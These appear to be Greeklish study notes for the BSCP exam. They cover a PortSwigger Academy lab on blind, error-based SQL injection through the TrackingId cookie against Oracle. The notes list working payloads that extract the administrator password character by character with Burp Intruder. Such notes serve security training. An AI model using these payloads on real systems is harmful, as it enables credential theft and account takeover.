# BSCP — Payloads & Μεθοδολογίες (PortSwigger Web Security Academy)

## SQL injection

### Blind SQL injection with conditional errors

**Μεθοδολογία:** Το tracking cookie `TrackingId` κανει blind SQLi σε Oracle DB. Prosthetontas quote vriskeis to syntax error, kai me `||(SELECT ... FROM dual)||` epivevaioneis oti einai Oracle. Chrisimopoieis conditional error me `CASE WHEN (condition) THEN TO_CHAR(1/0) ELSE ''` (divide-by-zero → error otan to condition einai true) gia na kaneis boolean/error-based exfiltration. Prota epivevaioneis oti yparxei o administrator, meta vriskeis to mikos tou password (20 chars), kai telos me `SUBSTR()` + Burp Intruder kaneis brute-force char-by-char kathe thesi (HTTP 500 = swstos char, 200 = lathos). Me to password kaneis login ws administrator.

Μη-code βήματα:
- Intercept to request me to `TrackingId` cookie sto Burp (as poume original `TrackingId=xyz`).
- Gia to mikos tou password: manual me Burp Repeater (`>1`, `>2`, `>3`, ... mexri na eksafanistei to error — mikos = 20).
- Gia to kathe char: steile to request sto Burp Intruder, vale payload position markers gyro apo to `a`, payloads = a-z kai 0-9, trexe to attack kai des poio payload exei HTTP 500.
- Epanelave gia kathe offset (1, 2, 3, ...) allazontas ton deuteroy arithmo tou `SUBSTR` mexri na mazepseis olo to password.
- "My account" → login ws administrator me to password.

**Payload(s):**

Append single quote (verify error):
```
TrackingId=xyz'
```

Two quotes (error disappears):
```
TrackingId=xyz''
```

Valid SQL subquery test:
```
TrackingId=xyz'||(SELECT '')||'
```

Specify table name (Oracle → no error):
```
TrackingId=xyz'||(SELECT '' FROM dual)||'
```

Non-existent table (returns error → confirms SQL):
```
TrackingId=xyz'||(SELECT '' FROM not-a-real-table)||'
```

Verify `users` table exists:
```
TrackingId=xyz'||(SELECT '' FROM users WHERE ROWNUM = 1)||'
```

Test condition true (1=1 → error):
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

Test condition false (1=2 → no error):
```
TrackingId=xyz'||(SELECT CASE WHEN (1=2) THEN TO_CHAR(1/0) ELSE '' END FROM dual)||'
```

Confirm `administrator` user exists:
```
TrackingId=xyz'||(SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Password length > 1:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>1 THEN to_char(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Password length > 2:
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>2 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Password length > 3 (and so on, length = 20):
```
TrackingId=xyz'||(SELECT CASE WHEN LENGTH(password)>3 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Extract char at position 1 (SUBSTR, before marking Intruder positions):
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

With Burp Intruder payload position markers (offset 1):
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,1,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

Offset 2:
```
TrackingId=xyz'||(SELECT CASE WHEN SUBSTR(password,2,1)='§a§' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
```

---
